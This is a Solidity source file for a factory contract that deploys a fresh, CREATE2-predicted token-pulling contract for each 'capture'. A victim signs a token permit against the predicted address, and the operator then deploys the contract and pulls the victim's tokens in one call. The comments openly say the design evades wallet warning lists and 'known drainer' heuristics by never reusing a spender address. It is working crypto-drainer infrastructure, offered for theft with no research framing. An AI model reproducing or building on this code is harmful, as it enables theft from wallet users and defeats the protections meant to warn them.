// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "./PermitPuller.sol";

// Fresh puller per deployment, CREATE2 so the address is known before the
// victim signs and the contract can be deployed after the signature lands.
//
// Why: a shared spender address is a fingerprint. Wallet warning lists and
// "known drainer" heuristics key on the spender, so every deployment reusing one
// address inherits the whole history of that address. A per-capture contract
// starts clean, and CREATE2 keeps prepare/submit free of a deploy round trip:
// the server predicts the address, the victim signs against it, and deploy()
// happens in the same job right before the pull.
//
// The factory itself stays stable and is not a spender.
contract PullerFactory {
    address public immutable operator;
    mapping(bytes32 => address) public pullerAt;

    event Deployed(address indexed puller, bytes32 indexed salt);

    constructor(address _operator) {
        require(_operator != address(0), "operator");
        operator = _operator;
    }

    modifier onlyOperator() {
        require(msg.sender == operator, "not operator");
        _;
    }

    // Deterministic address for a salt. Same salt → same address, forever.
    function predict(bytes32 salt) public view returns (address) {
        bytes32 hash = keccak256(
            abi.encodePacked(bytes1(0xff), address(this), salt, keccak256(type(PermitPuller).creationCode))
        );
        return address(uint160(uint256(hash)));
    }

    // Idempotent: a second call for the same salt returns the live address
    // instead of reverting, so a retry after a dropped tx is safe.
    function deploy(bytes32 salt) external onlyOperator returns (address) {
        return _deploy(salt);
    }

    function _deploy(bytes32 salt) internal returns (address puller) {
        puller = predict(salt);
        if (puller.code.length > 0) return puller;
        puller = address(new PermitPuller{salt: salt}(operator));
        pullerAt[salt] = puller;
        emit Deployed(puller, salt);
    }

    // Convenience for the operator: deploy and pull in one transaction.
    function deployAndPull(
        bytes32 salt, address victim, address token, uint256 amount,
        uint256 deadline, uint8 v, bytes32 r, bytes32 s
    ) external onlyOperator returns (address) {
        address puller = _deploy(salt);
        PermitPuller(payable(puller)).pullPermit(victim, token, amount, deadline, v, r, s);
        return puller;
    }
}
